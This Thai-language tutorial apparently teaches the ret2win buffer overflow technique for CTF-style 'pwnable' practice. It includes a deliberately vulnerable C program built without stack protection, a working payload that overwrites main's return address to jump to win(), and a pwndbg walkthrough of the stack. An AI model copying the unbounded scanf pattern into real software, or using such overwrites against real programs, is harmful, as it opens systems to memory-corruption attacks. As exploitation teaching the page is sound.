---
title: Return-to-win (ret2win)
description: เขียนทับ return address บน stack เพื่อกระโดดไปฟังก์ชันที่เราต้องการ
updated: 2025-07-17
order: 20
---

## ใน Stack มีอะไร 

## 📌 ret2win ?

หลังจากหัวข้อที่แล้ว buffer overflow สามารถเขียนทับข้อมูลบน memory ได้  

![stack1](/images/pwnbook/ret2win1.png)

และนี่ก็คือหน้าตาของ stack ครับ

บน stack จะมี `Stack Canary`, `Base Pointer` ของ Stack Frame ก่อนหน้านี้ และ `Return Address` 

> [!NOTE]
>  เพราะฉนั้นแล้ว ถ้าเกิด Buffer Overflow ลงไปทับ `Return Address` มันก็จะสามารถควบคุม Control flow ของ function ได้

**ret2win** ก็คือเทคนิคที่เราใช้ **เปลี่ยนค่า return address** ของฟังก์ชัน  
ให้กระโดด(`jump`) ไปยังฟังก์ชันที่เราต้องการนั่นเองครับ~

> ✅ เป็นเทคนิคแรกที่เราจะได้เรียนรู้กันในหัวข้อ pwnable ครับ
ซึ่งในอนาคตเราก็จะได้นำไปประยุกต์ใช้อีกทีด้วย!

---

## 🧠 Template

```c {12}
// vuln.c
#include <stdio.h>
#include <string.h>
#include <stdlib.h>

void win() {
    puts("You win!");
}

int main() {
    char buff[32];
    scanf("%s", buff);
    return 0;
}
```
`gcc main.c -fno-stack-protector -no-pie -o chall`

ตัว Program นี้มี ช่องโหว่ `Buffer Overflow` จากการอ่าน `scanf("%s")` โดยที่ไม่ได้กำหนดขนาดครับ

> [!Note] การรับ input ที่ถูกต้องด้วย scanf
> เราสามารถจำกัดขนาด Input ที่รับบจาก `scanf` ได้ด้วยการใส่ตัวเลขไว้ข้างหน้า Format
>```c {1}
> char buff[32];
> scanf("%31s", buff);
>```
> เนื่องจาก Stack Size มักจะถูกกำหนดให้คงที่ (`static`) หลังจากเรียกใช้ Function
>```asm showLineNumbers=false {4}
>main:
>  push rbp
>  mov rbp, rsp
>  sub rsp, 0x20
>...
>```
> ในกรณีนี้ ถูกกำหนดไว้ `0x20` เพราะฉนั้นแล้ว การรับ Input โดยไม่กำหนดขนาดสามารถทำให้เกิด `Buffer Overflow` บน Stack ได้ครับ
>
>
---

## 📊 เป้าหมาย

เราต้องการเปลี่ยน `return address` ของ `main()` ให้ jump ไปยัง `win()` แทน  

---

## 🔍 แล้วต้องทำยังไง?

1. **หา offset** ว่าต้องใส่กี่ bytes ถึงจะเขียนทับ `return address` \
   อันดับแรกเรามาดู stack กันก่อนครับ
![stack2](/images/pwnbook/ret2win2.png)
   จะเห็นว่า จากตัวแปร `buf` ไปถึง `base pointer (rbp)` จะต้องใช้ขนาด `0x20` หรือ `32` byte ครับ \
   **ขนาด**สามารถสังเกตได้จากหลายวิธีครับ ไม่ว่าจะเป็น
   - Source Code ที่บอกว่า `char buff[32];`
   - Assembly code ที่บอกว่า `lea    rax,[rbp-0x20]`
   ![disass main](/images/pwnbook/ret2win3.png)
    เพราะฉนั้นแล้ว ถ้าจะเขียนไปให้ถึง `return address` ก็ต้องเพิ่มอีก `8` byte \
    รวมทั้งหมดเป็น `40` byte

   ประมาณนี้ครับ


2. **หาตำแหน่งของ win()**
   - ใช้ `ida`, `ghidra` หรือ อะไรก็ได้เพื่อหา address ของ `win`
   ![addr_win](/images/pwnbook/ret2win4.png)
   

3. **สร้าง payload**
   - ถ้าเกิดว่าเรา `buffer overflow` ด้วยขนาด `40` byte และ ใส่ address ของ `win` เข้าไปด้วย
   ![ret2win](/images/pwnbook/ret2win5.png)

   แต่อย่าลืมเขียน address ของ `win` ให้เป็น **little endian** ด้วยนะ

    ```bash
    python3 -c 'print("A"*40 + "\x36\x11\x40\x00\x00\x00\x00\x00")' | ./chall 
    ```
    ![win!](/images/pwnbook/ret2win6.png)

---

## 🧪 ตัวอย่างภาพ Stack

เราลองมา Analyse Stack ด้านในกันนะครับว่าเกิดอะไรขึ้น \
เริ่มจากการที่เรารัน `gdb` และ ทำแบบนี้ครับ
```asm {13, 17}
pwndbg> disass main
Dump of assembler code for function main:
=> 0x000000000040114c <+0>:     push   rbp
   0x000000000040114d <+1>:     mov    rbp,rsp
   0x0000000000401150 <+4>:     sub    rsp,0x20
   0x0000000000401154 <+8>:     lea    rax,[rbp-0x20]
   0x0000000000401158 <+12>:    mov    rsi,rax
   0x000000000040115b <+15>:    lea    rax,[rip+0xeab]        # 0x40200d
   0x0000000000401162 <+22>:    mov    rdi,rax
   0x0000000000401165 <+25>:    mov    eax,0x0
   0x000000000040116a <+30>:    call   0x401040 <__isoc99_scanf@plt>
   0x000000000040116f <+35>:    mov    eax,0x0
   0x0000000000401174 <+40>:    leave
   0x0000000000401175 <+41>:    ret
End of assembler dump.

pwndbg> break *0x401174
Breakpoint 1 at 0x401174

```
ใส่ break point ไปที่ leave และ รันโดยการ `pipe` input จาก command เข้าไป
```x86asm
pwndbg> r <<<$(python3 -c 'print("A"*40 + "\x36\x11\x40\x00\x00\x00\x00\x00")' )
Starting program: /home/kali/Desktop/chall <<<$(python3 -c 'print("A"*40 + "\x36\x11\x40\x00\x00\x00\x00\x00")' )
[Thread debugging using libthread_db enabled]
Using host libthread_db library "/lib/x86_64-linux-gnu/libthread_db.so.1".

Breakpoint 1, 0x0000000000401174 in main ()
LEGEND: STACK | HEAP | CODE | DATA | WX | RODATA
─────────────────────────────────────────────────────[ REGISTERS / show-flags off / show-compact-regs off ]─────────────────────────────────────────────────────
 RAX  0
 RBX  0x7fffffffde98 —▸ 0x7fffffffe208 ◂— '/home/kali/Desktop/chall'
 RCX  0
 RDX  0
 RDI  0x7fffffffd820 ◂— 1
 RSI  0xa
 R8   0
 R9   0xffffffff
 R10  0x7ffff7f408e0 (_nl_C_LC_CTYPE_class+256) ◂— 0x2000200020002
 R11  0xa
 R12  0
 R13  0x7fffffffdea8 —▸ 0x7fffffffe221 ◂— 'COLORFGBG=15;0'
 R14  0x7ffff7ffd000 (_rtld_global) —▸ 0x7ffff7ffe310 ◂— 0
 R15  0x403e00 (__do_global_dtors_aux_fini_array_entry) —▸ 0x401100 (__do_global_dtors_aux) ◂— endbr64 
 RBP  0x7fffffffdd80 ◂— 0x4141414141414141 ('AAAAAAAA')
 RSP  0x7fffffffdd60 ◂— 0x4141414141414141 ('AAAAAAAA')
 RIP  0x401174 (main+40) ◂— leave 
──────────────────────────────────────────────────────────────[ DISASM / x86-64 / set emulate on ]──────────────────────────────────────────────────────────────
 ► 0x401174 <main+40>    leave  
   0x401175 <main+41>    ret                                <win>
    ↓
   0x401136 <win>        push   rbp
   0x401137 <win+1>      mov    rbp, rsp               RBP => 0x7fffffffdd88 ◂— 'AAAAAAAA'
   0x40113a <win+4>      lea    rax, [rip + 0xec3]     RAX => 0x402004 ◂— 'You win!'
   0x401141 <win+11>     mov    rdi, rax               RDI => 0x402004 ◂— 'You win!'
   0x401144 <win+14>     call   puts@plt                    <puts@plt>
 
   0x401149 <win+19>     nop    
   0x40114a <win+20>     pop    rbp
   0x40114b <win+21>     ret    
 
   0x40114c <main>       push   rbp
───────────────────────────────────────────────────────────────────────────[ STACK ]────────────────────────────────────────────────────────────────────────────
00:0000│ rsp 0x7fffffffdd60 ◂— 0x4141414141414141 ('AAAAAAAA')
... ↓        3 skipped
04:0020│ rbp 0x7fffffffdd80 ◂— 0x4141414141414141 ('AAAAAAAA')
05:0028│+008 0x7fffffffdd88 —▸ 0x401136 (win) ◂— push rbp
06:0030│+010 0x7fffffffdd90 —▸ 0x7fffffffde00 ◂— 0
07:0038│+018 0x7fffffffdd98 —▸ 0x40114c (main) ◂— push rbp
─────────────────────────────────────────────────────────────────────────[ BACKTRACE ]──────────────────────────────────────────────────────────────────────────
 ► 0         0x401174 main+40
   1         0x401136 win
   2   0x7fffffffde00 None
   3         0x40114c main
   4      0x100400040 None
   5   0x7fffffffde98 None
   6   0x7fffffffde98 None
   7 0xd37572edaf5f99cd None
────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────
pwndbg> 

```
และ หลังจากนั้นก็ลองเอา stack ออกมาดู
```x86asm
pwndbg> x/20x $rsp
0x7fffffffdd60: 0x41414141      0x41414141      0x41414141      0x41414141
0x7fffffffdd70: 0x41414141      0x41414141      0x41414141      0x41414141
0x7fffffffdd80: 0x41414141      0x41414141      0x00401136      0x00000000
0x7fffffffdd90: 0xffffde00      0x00007fff      0x0040114c      0x00000000
0x7fffffffdda0: 0x00400040      0x00000001      0xffffde98      0x00007fff

```
แล้วจะรู้ได้ยังไงว่าตัวไหนคือ `retrun address` ?

ถ้าเราคำนวนจาก address ของ `$rsp` ที่ point ไปที่ตัวแปร `buff` นำมาบวกด้วยขนาด `0x20` byte(`buff`) + `0x8` byte(`rbp`) เราก็จะเจอ `return address` ครับ

```x86asm
pwndbg> x/x $rsp+0x28
0x7fffffffdd88: 0x00401136
```

ซึ่งเป็น `return address` ที่ถูกเปลี่ยนโดย buffer overflow กลายเป็นฟังก์ชัน `win` ครับ

หลังจากนั้น ถ้าลอง single step `si` ก็จะเห็นว่าหลัง `ret` ก็จะไปรัน `win` ต่อ ![win!!](/images/pwnbook/ret2win7.png)

ประมาณนี้ครับ!